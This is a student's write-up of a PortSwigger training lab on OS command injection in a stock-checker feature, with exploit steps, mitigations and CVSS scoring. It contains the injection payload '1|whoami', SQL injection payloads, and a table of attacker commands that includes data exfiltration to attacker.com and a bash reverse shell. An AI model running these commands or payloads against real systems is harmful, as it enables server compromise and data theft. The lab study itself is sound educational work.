# Security Lab Writeup

**Name:** Siddharth R
**Roll No:** 23bcs10076

---

# Lab: OS Command Injection — Simple Case

---

## Title

**OS Command Injection in Product Stock Checker Allowing Arbitrary Command Execution**

---

## Description

The application contains an OS Command Injection vulnerability in its product stock checker feature. When a user checks the stock level for a product, the application constructs and executes a shell command on the server using user-supplied `productID` and `storeID` parameters — without any sanitization or validation.

The application likely executes a backend shell command similar to:

```bash
stockcheck.pl <productID> <storeID>
```

or equivalently:

```bash
/usr/bin/stockcheck --product 1 --store 1
```

Because user input is directly embedded into a shell command string, an attacker can inject additional OS commands using shell metacharacters. The application returns the raw command output in the HTTP response, making this an **in-band** (visible output) command injection — the simplest and most directly exploitable variant.

---

## Steps to Exploit

1. Navigate to any product page in the application.
2. Click **"Check stock"** for a product to trigger the stock checker request.
3. Intercept the outgoing POST request using **Burp Suite**.
4. Locate the `storeID` parameter in the intercepted request body.
5. Modify the `storeID` parameter value to:
   ```
   1|whoami
   ```
6. Forward the modified request.
7. Observe that the HTTP response now contains the name of the OS user running the web application (e.g., `peter-XYZ`), confirming successful command execution.

---

## Proof of Concept
![alt text](image.png)



### Payload

```
1|whoami
```

### Original Shell Command (assumed)

```bash
stockcheck.pl 1 1
```

### Modified Shell Command (after injection)

```bash
stockcheck.pl 1 1|whoami
```

### Explanation

- The `|` (pipe) character is a Unix shell metacharacter that chains two commands — the output of the first command becomes the input of the second.
- By injecting `1|whoami`, the attacker appends a second command (`whoami`) to the original shell invocation.
- The shell executes both commands. Since the application returns raw output to the HTTP response, the output of `whoami` (the current OS username) is returned directly to the attacker.
- This confirms **Remote Code Execution (RCE)** on the server — the attacker can substitute `whoami` with any arbitrary OS command.

### Other Commands an Attacker Could Run

| Command | Purpose |
|---|---|
| `whoami` | Identify current OS user |
| `id` | Show user ID, group memberships |
| `uname -a` | Reveal OS version and kernel info |
| `cat /etc/passwd` | Enumerate system users |
| `ls /var/www/` | List web application files |
| `cat /etc/hostname` | Retrieve server hostname |
| `curl attacker.com` | Exfiltrate data / test outbound connectivity |
| `bash -i >& /dev/tcp/attacker.com/4444 0>&1` | Establish a reverse shell |

---

## Impact

- **Remote Code Execution (RCE):** The attacker can execute arbitrary operating system commands with the privileges of the web server process.
- **Full Server Compromise:** If the web server runs with elevated privileges, the attacker can read, write, or delete any file on the system.
- **Sensitive Data Exfiltration:** Access to configuration files, database credentials, API keys, and environment variables (`.env`, `settings.py`, `wp-config.php`, etc.).
- **Lateral Movement:** The compromised server can be used as a pivot point to attack other internal systems.
- **Persistence:** An attacker can install backdoors, cron jobs, or web shells to maintain long-term access.
- **Denial of Service:** Commands like `rm -rf /` or `fork bombs` can destroy the server's availability.
- **Complete loss of Confidentiality, Integrity, and Availability** of the application and its underlying infrastructure.

---

## Mitigation / Remediation

1. **Never Pass User Input to Shell Commands:**
   The most effective fix is to avoid invoking OS commands with user-supplied data entirely. Use language-native libraries instead.

   ```python
   # Vulnerable — shell injection possible
   import os
   os.system("stockcheck.pl " + product_id + " " + store_id)

   # Secure — use subprocess with a list (no shell interpolation)
   import subprocess
   result = subprocess.run(
       ["stockcheck.pl", product_id, store_id],
       capture_output=True, text=True
   )
   ```

   Passing arguments as a **list** (not a string) to `subprocess.run()` with `shell=False` (the default) prevents shell metacharacter interpretation entirely.

2. **Whitelist Input Validation:**
   If product and store IDs are expected to be integers, validate strictly on the server side.

   ```python
   if not store_id.isdigit():
       raise ValueError("Invalid storeID")
   ```

3. **Escape Shell Metacharacters:**
   If shell invocation is absolutely unavoidable, use `shlex.quote()` (Python) or equivalent to safely escape inputs. This is a secondary defense — avoid relying on it alone.

   ```python
   import shlex, subprocess
   cmd = f"stockcheck.pl {shlex.quote(product_id)} {shlex.quote(store_id)}"
   subprocess.run(cmd, shell=True)
   ```

4. **Apply the Principle of Least Privilege:**
   Run the web application under a low-privileged OS user with no sudo rights, restricted filesystem access, and no network egress unless required.

5. **Disable Unnecessary System Functions:**
   In interpreted languages (PHP, Python, etc.), disable or restrict shell execution functions where not needed (`exec`, `system`, `shell_exec`, `passthru`, `popen`).

6. **Implement a Web Application Firewall (WAF):**
   Deploy a WAF to detect and block requests containing shell metacharacters (`|`, `;`, `&`, `` ` ``, `$(`, `>`, `<`) in sensitive parameters.

7. **Monitor and Alert on Anomalous Process Execution:**
   Set up server-side monitoring (e.g., auditd, Falco) to alert on unexpected child processes spawned by the web server.

---

## CVSS Score

| Metric | Value |
|---|---|
| **CVSS Version** | 3.1 |
| **Score** | 9.8 (Critical) |
| **Vector String** | `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H` |

### CVSS Justification

| Metric | Value | Justification |
|---|---|---|
| **Attack Vector** | Network (AV:N) | Exploitable remotely via a standard HTTP POST request |
| **Attack Complexity** | Low (AC:L) | No special conditions, prior knowledge, or race conditions required |
| **Privileges Required** | None (PR:N) | No authentication needed to access the stock checker feature |
| **User Interaction** | None (UI:N) | Attacker acts independently; no victim interaction required |
| **Scope** | Unchanged (S:U) | Impact contained within the web application's execution context |
| **Confidentiality Impact** | High (C:H) | Attacker can read any file accessible to the web server process |
| **Integrity Impact** | High (I:H) | Attacker can write, modify, or delete files and install backdoors |
| **Availability Impact** | High (A:H) | Attacker can crash, halt, or destroy the server and its services |

---

## Comparison with Previous Labs

| Attribute | Category Filter SQLi | Login Bypass SQLi | OS Command Injection |
|---|---|---|---|
| **Vulnerability Type** | SQL Injection | SQL Injection | OS Command Injection |
| **Injection Point** | GET param (`category`) | POST param (`username`) | POST param (`storeID`) |
| **Payload** | `' OR 1=1--` | `administrator'--` | `1\|whoami` |
| **Target** | Database layer | Auth logic | Operating system |
| **Auth Required** | No | No | No |
| **CVSS Score** | 5.3 Medium | 9.8 Critical | 9.8 Critical |
| **Worst-Case Impact** | Read hidden DB rows | Admin account takeover | Full server RCE |

---

## References

- [PortSwigger Web Security Academy – OS Command Injection](https://portswigger.net/web-security/os-command-injection)
- [PortSwigger – OS Command Injection Simple Case Lab](https://portswigger.net/web-security/os-command-injection/lab-simple)
- [OWASP Command Injection](https://owasp.org/www-community/attacks/Command_Injection)
- [OWASP OS Command Injection Defense Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/OS_Command_Injection_Defense_Cheat_Sheet.html)
- [CWE-78: Improper Neutralization of Special Elements used in an OS Command](https://cwe.mitre.org/data/definitions/78.html)

---

**Name:** Siddharth R
**Roll No:** 23bcs10076
